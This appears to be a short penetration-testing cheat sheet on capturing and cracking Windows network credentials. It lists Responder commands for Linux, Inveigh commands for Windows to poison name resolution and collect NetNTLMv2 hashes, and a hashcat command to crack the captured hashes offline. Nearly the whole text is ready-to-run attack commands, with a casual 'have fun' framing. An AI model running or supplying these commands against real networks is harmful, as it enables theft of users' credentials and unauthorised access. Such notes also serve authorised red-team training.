
# From Linux
Use responder:
```
responder -I <if> | tee ./responder.out
```
Extract all your hashes from `./responder.out`. Have fun lol.

---
# From Windows
Use inveigh PowerShell module:
```powershell-session
Import-Module .\Inveigh.ps1
Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
```
Use inveigh PE:
```powershell-session
.\Inveigh.exe
```
The session not interactive yet. Press ESC to get in to interactive mode. Run `HELP` for a list cool stuff. For grabbing the responses:
```
GET NTLMV2UNIQUE
```
---
# Cracking Hashes
NetNTLMv2:
```
hashcat -m 5600 -a 0 ./hashfile ./wordlist
```
